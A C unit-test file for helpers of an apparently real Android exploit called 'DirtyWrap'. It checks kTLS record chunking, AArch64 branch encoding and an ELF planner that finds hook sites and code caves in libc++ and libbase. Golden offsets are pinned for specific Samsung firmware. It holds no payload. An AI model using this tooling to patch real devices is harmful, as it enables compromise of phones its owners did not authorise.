/*
 * Host test for the DirtyWrap record geometry and the libc++ hook planner.
 *
 * Build and run (no device, no NDK):
 *   gcc -I p7a/dirtywrap/src -o /tmp/dwtest p7a/dirtywrap/test/dw_geometry_test.c
 *   /tmp/dwtest
 *
 * Only free functions and the file reader are exercised; nothing here touches
 * kTLS, the kernel or a device.
 */
#include <stdio.h>
#include <stdlib.h>
#include <string.h>
#include <unistd.h>
#include <fcntl.h>
#include <stdint.h>
#include <linux/elf.h>

#include "dw_geometry.h"

/* The planner lives in elf_parser.c, which is compiled into the exploit. */
int find_hook_target(const char *libcxx, const char *symname,
                     uint64_t *hook_target, uint64_t *payload_target,
                     uint32_t *first_instruction, size_t shellcode_size);

#define DW_ST_INFO(bind, type) (((bind) << 4) + ((type) & 0xf))

static int failures;

static void check(int cond, const char *what) {
    if (cond) {
        printf("ok   %s\n", what);
    } else {
        printf("FAIL %s\n", what);
        failures++;
    }
}

/* ---- record geometry --------------------------------------------------- */

static void test_chunk_limit(void) {
    const size_t page = 4096;

    /* A page-aligned, page-sized write must leave the 45 overhead bytes out:
     * the old code sent 4096 and left the record straddling the boundary. */
    check(dw_chunk_limit(page, 0) == page - DW_RECORD_OVERHEAD,
          "aligned page start leaves record overhead behind");
    check(dw_chunk_limit(page, page) == page - DW_RECORD_OVERHEAD,
          "second aligned page behaves the same");
    check(dw_chunk_limit(page, 0) == 4051, "chunk limit is page_size - 45");

    /* Near the end of a page the remaining space is smaller than the max. */
    check(dw_chunk_limit(page, page - 10) == 10,
          "tail of a page is limited by the page end");
    check(dw_chunk_limit(page, page - 100) == 100,
          "tail smaller than max still yields its exact size");

    /* A 16 KiB page must not be treated as 4 KiB. */
    check(dw_chunk_limit(16384, 0) == 16384 - DW_RECORD_OVERHEAD,
          "16 KiB page uses its own size");
    check(dw_chunk_limit(16384, 16384 - 10) == 10,
          "16 KiB page tail is clamped to the page end");

    /* Never zero: a zero-length chunk would loop forever. */
    check(dw_chunk_limit(page, 0) > 0, "chunk limit is never zero");
    check(dw_chunk_limit(16, 0) > 0, "degenerate page size still makes progress");
}

/* ---- relocation and branch encoding ------------------------------------ */

static void test_insn_relocatable(void) {
    check(!dw_insn_relocatable(0x14000010), "B is not relocatable");
    check(!dw_insn_relocatable(0x94000010), "BL is not relocatable");
    check(!dw_insn_relocatable(0x54000040), "B.eq is not relocatable");
    check(!dw_insn_relocatable(0x34000040), "CBZ is not relocatable");
    check(!dw_insn_relocatable(0x35000040), "CBNZ is not relocatable");
    check(!dw_insn_relocatable(0x36000040), "TBZ is not relocatable");
    check(!dw_insn_relocatable(0x10000040), "ADR is not relocatable");
    check(!dw_insn_relocatable(0x90000040), "ADRP is not relocatable");
    check(!dw_insn_relocatable(0x58000040), "LDR (literal) is not relocatable");
    check(!dw_insn_relocatable(0xD61F0000), "BR is not relocatable");
    check(!dw_insn_relocatable(0xD63F0000), "BLR is not relocatable");
    check(!dw_insn_relocatable(0xD4000001), "SVC is not relocatable");

    /* Ordinary data-processing and load/store instructions do relocate. */
    check(dw_insn_relocatable(0xA9BF7BFD), "STP x29,x30 relocates");
    check(dw_insn_relocatable(0x910003FD), "MOV x29,sp relocates");
    check(dw_insn_relocatable(0xF9400000), "LDR x0,[x0] relocates");
    check(dw_insn_relocatable(0xD503245F), "BTI c relocates (it is a NOP)");
    check(dw_insn_relocatable(0xAA0003E0), "MOV x0,x0 relocates");
}

static void test_encode_branch(void) {
    uint32_t insn = 0;

    check(dw_encode_branch(0x1000, 0x1004, &insn) == 0 && insn == 0x14000001,
          "+4 encodes as B #4");
    check(dw_encode_branch(0x1000, 0x1000, &insn) == 0 && insn == 0x14000000,
          "self branch encodes as B #0");
    check(dw_encode_branch(0x1000, 0x0FFC, &insn) == 0 && insn == 0x17FFFFFF,
          "-4 encodes as B #-4");

    /* Unaligned ends and unaligned deltas must be refused, not masked. */
    check(dw_encode_branch(0x1000, 0x1002, &insn) == -1, "unaligned target refused");
    check(dw_encode_branch(0x1001, 0x1004, &insn) == -1, "unaligned source refused");

    /* +-128 MiB is the signed 26-bit immediate range; one past each end fails. */
    check(dw_encode_branch(0, (uint64_t)((1 << 27) - 4), &insn) == 0,
          "farthest reachable +128 MiB-4 encodes");
    check(dw_encode_branch(0, (uint64_t)(1 << 27), &insn) == -1,
          "+128 MiB (one past the immediate range) refused");
    check(dw_encode_branch((uint64_t)(1 << 27), 0, &insn) == 0,
          "farthest reachable -128 MiB encodes");
    check(dw_encode_branch((uint64_t)(1 << 27) + 4, 0, &insn) == -1,
          "past -128 MiB refused");
}

/* ---- ELF planner ------------------------------------------------------- */

/* Build a synthetic aarch64 shared object: one exec PT_LOAD, a .dynsym with a
 * single symbol pointing at `sym_off`, and a zero-filled gap to place a cave. */
struct built_elf {
    unsigned char *buf;
    size_t len;
    uint64_t exec_off;
    uint64_t sym_file_off;
};

static void put(void *p, const void *src, size_t n) { memcpy(p, src, n); }

static int build_elf(struct built_elf *out, uint64_t cave_bytes,
                     int machine, int corrupt_tables) {
    const size_t eh = sizeof(Elf64_Ehdr);
    const size_t ph = sizeof(Elf64_Phdr);
    const size_t sh = sizeof(Elf64_Shdr);
    const size_t exec_off = 0x1000;
    /* code: BTI, a relocatable body, then `cave_bytes` of zero padding */
    const size_t code_words = 16;
    const size_t code_len = code_words * 4 + cave_bytes;
    const size_t exec_filesz = code_len;
    const size_t dynstr_off = exec_off + ((exec_filesz + 0xFFF) & ~(size_t)0xFFF);
    const char dynstr[] = "\0hook\0";
    const size_t dynsym_off = dynstr_off + ((sizeof(dynstr) + 7) & ~(size_t)7);
    const size_t dynsym_size = sizeof(Elf64_Sym);
    const size_t shstr_off = dynsym_off + dynsym_size;
    const char shstr[] = "\0.text\0.dynstr\0.dynsym\0.shstrtab\0";
    const size_t shoff = (shstr_off + sizeof(shstr) + 7) & ~(size_t)7;
    const size_t total = shoff + 5 * sh;

    unsigned char *b = calloc(1, total);
    if (!b) return -1;

    Elf64_Ehdr *e = (Elf64_Ehdr *)b;
    memcpy(e->e_ident, "\x7f""ELF", 4);
    e->e_ident[EI_CLASS] = ELFCLASS64;
    e->e_ident[EI_DATA] = ELFDATA2LSB;
    e->e_ident[EI_VERSION] = EV_CURRENT;
    e->e_type = ET_DYN;
    e->e_machine = (uint16_t)(corrupt_tables ? 62 /* x86-64 */ : machine);
    e->e_version = EV_CURRENT;
    e->e_ehsize = (uint16_t)eh;
    e->e_phentsize = (uint16_t)ph;
    e->e_phoff = eh;
    e->e_phnum = 1;
    e->e_shentsize = (uint16_t)sh;
    e->e_shoff = shoff;
    e->e_shnum = 5;
    e->e_shstrndx = 4;

    Elf64_Phdr *p = (Elf64_Phdr *)(b + eh);
    p->p_type = PT_LOAD;
    p->p_flags = PF_R | PF_X;
    p->p_offset = exec_off;
    p->p_vaddr = 0x10000;
    p->p_filesz = exec_filesz;
    p->p_memsz = exec_filesz;
    p->p_align = 0x1000;

    /* BTI c, then MOV x0, x0, then NOPs; the tail is the zero cave */
    {
        uint32_t insn[16];
        insn[0] = 0xD503245F;                 /* BTI c  */
        insn[1] = 0xAA0003E0;                 /* MOV x0, x0 */
        for (int i = 2; i < 16; i++) insn[i] = 0xD503201F;  /* NOP */
        put(b + exec_off, insn, sizeof(insn));
        memset(b + exec_off + sizeof(insn), 0, cave_bytes);
    }

    put(b + dynstr_off, dynstr, sizeof(dynstr));

    Elf64_Sym *sym = (Elf64_Sym *)(b + dynsym_off);
    sym->st_name = 1;                 /* "hook" */
    sym->st_info = DW_ST_INFO(1 /* STB_GLOBAL */, 2 /* STT_FUNC */);
    sym->st_value = 0x10000;          /* == exec segment vaddr */

    put(b + shstr_off, shstr, sizeof(shstr));

    /* .text, .dynstr, .dynsym, .shstrtab (+ null section) */
    Elf64_Shdr *s = (Elf64_Shdr *)(b + shoff);
    s[1].sh_name = 1;  s[1].sh_type = SHT_PROGBITS; s[1].sh_flags = SHF_ALLOC | SHF_EXECINSTR;
    s[1].sh_offset = exec_off; s[1].sh_size = exec_filesz;
    s[2].sh_name = 7;  s[2].sh_type = SHT_STRTAB;   s[2].sh_flags = SHF_ALLOC;
    s[2].sh_offset = dynstr_off; s[2].sh_size = sizeof(dynstr);
    s[3].sh_name = 15; s[3].sh_type = SHT_DYNSYM;   s[3].sh_flags = SHF_ALLOC;
    s[3].sh_offset = dynsym_off; s[3].sh_size = dynsym_size;
    s[3].sh_entsize = sizeof(Elf64_Sym);
    s[4].sh_name = 23; s[4].sh_type = SHT_STRTAB;
    s[4].sh_offset = shstr_off; s[4].sh_size = sizeof(shstr);

    out->buf = b;
    out->len = total;
    out->exec_off = exec_off;
    out->sym_file_off = exec_off;     /* symbol at segment start */
    return 0;
}

static const char *write_temp(const struct built_elf *e) {
    static char path[64];
    snprintf(path, sizeof(path), "/tmp/dwelfXXXXXX");
    int fd = mkstemp(path);
    if (fd < 0) return NULL;
    if (write(fd, e->buf, e->len) != (ssize_t)e->len) { close(fd); return NULL; }
    close(fd);
    return path;
}

int main(void) {
    printf("== record geometry ==\n");
    test_chunk_limit();
    printf("\n== relocation ==\n");
    test_insn_relocatable();
    printf("\n== branch encoding ==\n");
    test_encode_branch();

    /* The planner is linked from the real source, so this also proves the
     * header and the parser compile together. */
    printf("\n== ELF planner ==\n");
    {
        struct built_elf e;
        const char *path;
        uint64_t hook = 0, payload = 0;
        uint32_t first = 0;

        check(build_elf(&e, 512, EM_AARCH64, 0) == 0, "synthetic aarch64 ELF built");
        path = write_temp(&e);
        check(path != NULL, "synthetic ELF written");
        if (path) {
            int rc = find_hook_target(path, "hook", &hook, &payload, &first, 256);
            check(rc == 0, "planner accepts a normal aarch64 ELF");
            check(hook == e.sym_file_off + 4,
                  "BTI preamble is skipped, hook lands on the next word");
            check(first == 0xAA0003E0, "hook word is the instruction after BTI");
            {
                uint64_t seg_end = e.exec_off + 64 + 512;
                uint64_t page_end = (payload & ~(uint64_t)4095) + 4096;
                check(payload >= e.exec_off && payload + 256 <= page_end,
                      "cave stays inside the mapped tail page");
                (void)seg_end;
            }
            check(payload % 4 == 0, "cave is instruction aligned");
            unlink(path);
        }
        free(e.buf);

        check(build_elf(&e, 512, 62, 0) == 0, "x86-64 ELF built");
        path = write_temp(&e);
        if (path) {
            int rc = find_hook_target(path, "hook", &hook, &payload, &first, 256);
            check(rc != 0, "planner refuses a non-aarch64 ELF");
            unlink(path);
        }
        free(e.buf);

        /* A cave request bigger than the exec segment's zero run must fail
         * instead of spilling into .dynstr or .dynsym. */
        check(build_elf(&e, 0, EM_AARCH64, 0) == 0, "ELF without an in-segment cave built");
        path = write_temp(&e);
        if (path) {
            uint64_t hook2 = 0, payload2 = 0;
            uint32_t first2 = 0;
            int rc = find_hook_target(path, "hook", &hook2, &payload2, &first2, 8192);
            check(rc != 0, "oversized cave request is refused, not placed in data");
            unlink(path);
        }
        free(e.buf);

        /* Truncated file: every table offset must be bounds-checked. */
        check(build_elf(&e, 512, EM_AARCH64, 0) == 0, "ELF for truncation test built");
        path = write_temp(&e);
        if (path) {
            uint64_t hook3 = 0, payload3 = 0;
            uint32_t first3 = 0;
            int rc;
            if (truncate(path, 64) == 0) {
                rc = find_hook_target(path, "hook", &hook3, &payload3, &first3, 256);
                check(rc != 0, "truncated ELF is refused");
            } else {
                check(0, "truncate for the truncated-ELF case");
            }
            unlink(path);
        }
        free(e.buf);

        /* Missing symbol: refuse rather than fall through to offset 0. */
        check(build_elf(&e, 512, EM_AARCH64, 0) == 0, "ELF for missing-symbol test built");
        path = write_temp(&e);
        if (path) {
            uint64_t hook4 = 0, payload4 = 0;
            uint32_t first4 = 0;
            int rc = find_hook_target(path, "nope", &hook4, &payload4, &first4, 256);
            check(rc != 0 && hook4 == 0, "unknown symbol is refused");
            unlink(path);
        }
        free(e.buf);
    }

    /* Real libraries from the porting tree, when they are present. They are
     * gitignored, so their absence is not a failure. */
    printf("\n== real libraries ==\n");
    {
        static const struct {
            const char *path;
            const char *sym;
            const char *label;
        } cases[] = {
            { "timerroot-port/work/f13/root/system/lib64/libc++.so",
              "_ZNSt3__113basic_ostreamIcNS_11char_traitsIcEEE6sentryC1ERS3_",
              "f13 libc++ (sentry ctor)" },
            { "sam_a1560/fota/RECOVERY/RAMDISK/system/lib64/libc++.so",
              "_ZNSt3__113basic_ostreamIcNS_11char_traitsIcEEE6sentryC1ERS3_",
              "a1560 libc++ (sentry ctor)" },
            { "sam_a1560/fota/RECOVERY/RAMDISK/system/lib64/libbase.so",
              "_ZN7android4base10LogMessageD1Ev",
              "a1560 libbase (LogMessage dtor)" },
        };
        for (size_t i = 0; i < sizeof(cases)/sizeof(cases[0]); i++) {
            uint64_t hook = 0, payload = 0;
            uint32_t first = 0;
            char what[160];
            int rc;

            if (access(cases[i].path, R_OK) != 0) {
                printf("skip %s (not checked out)\n", cases[i].label);
                continue;
            }
            rc = find_hook_target(cases[i].path, cases[i].sym, &hook,
                                  &payload, &first, 480);
            snprintf(what, sizeof(what), "%s plans a hook", cases[i].label);
            check(rc == 0, what);
            if (rc == 0) {
                snprintf(what, sizeof(what), "%s cave is word aligned",
                         cases[i].label);
                check(payload % 4 == 0, what);
                snprintf(what, sizeof(what), "%s hook word is not PC-relative",
                         cases[i].label);
                check(dw_insn_relocatable(first), what);
            }
        }
    }

    /* The hardened planner must not move a hook that already works: the
     * expected values below are the offsets the previous parser chose, which
     * are the sites the chain was verified with. A change here is a change to
     * what gets patched on a device, so it has to be deliberate. */
    printf("\n== planner stability ==\n");
    {
        static const struct {
            const char *path;
            const char *sym;
            uint64_t hook;
            uint64_t cave;
            uint32_t first;
        } golden[] = {
            { "timerroot-port/work/f13/root/system/lib64/libc++.so",
              "_ZNSt3__113basic_ostreamIcNS_11char_traitsIcEEE6sentryC1ERS3_",
              0xb4ae8, 0x10faa8, 0xf9400028 },
            { "sam_a1560/fota/RECOVERY/RAMDISK/system/lib64/libc++.so",
              "_ZNSt3__113basic_ostreamIcNS_11char_traitsIcEEE6sentryC1ERS3_",
              0x625d0, 0xa6bf0, 0xa9be7bfd },
            { "sam_a1560/fota/RECOVERY/RAMDISK/system/lib64/libbase.so",
              "_ZN7android4base10LogMessageD1Ev",
              0x168f0, 0x3d560, 0xd10183ff },
        };
        for (size_t i = 0; i < sizeof(golden)/sizeof(golden[0]); i++) {
            uint64_t hook = 0, payload = 0;
            uint32_t first = 0;
            char what[160];
            int rc;

            if (access(golden[i].path, R_OK) != 0) {
                printf("skip %s (not checked out)\n", golden[i].path);
                continue;
            }
            rc = find_hook_target(golden[i].path, golden[i].sym, &hook,
                                  &payload, &first, 480);
            snprintf(what, sizeof(what), "%s keeps its verified hook",
                     golden[i].path);
            check(rc == 0 && hook == golden[i].hook && first == golden[i].first,
                  what);
            snprintf(what, sizeof(what), "%s keeps its verified cave",
                     golden[i].path);
            check(rc == 0 && payload == golden[i].cave, what);
        }
    }

    printf("\n%s (%d failure%s)\n", failures ? "FAILED" : "all passed",
           failures, failures == 1 ? "" : "s");
    return failures ? 1 : 0;
}
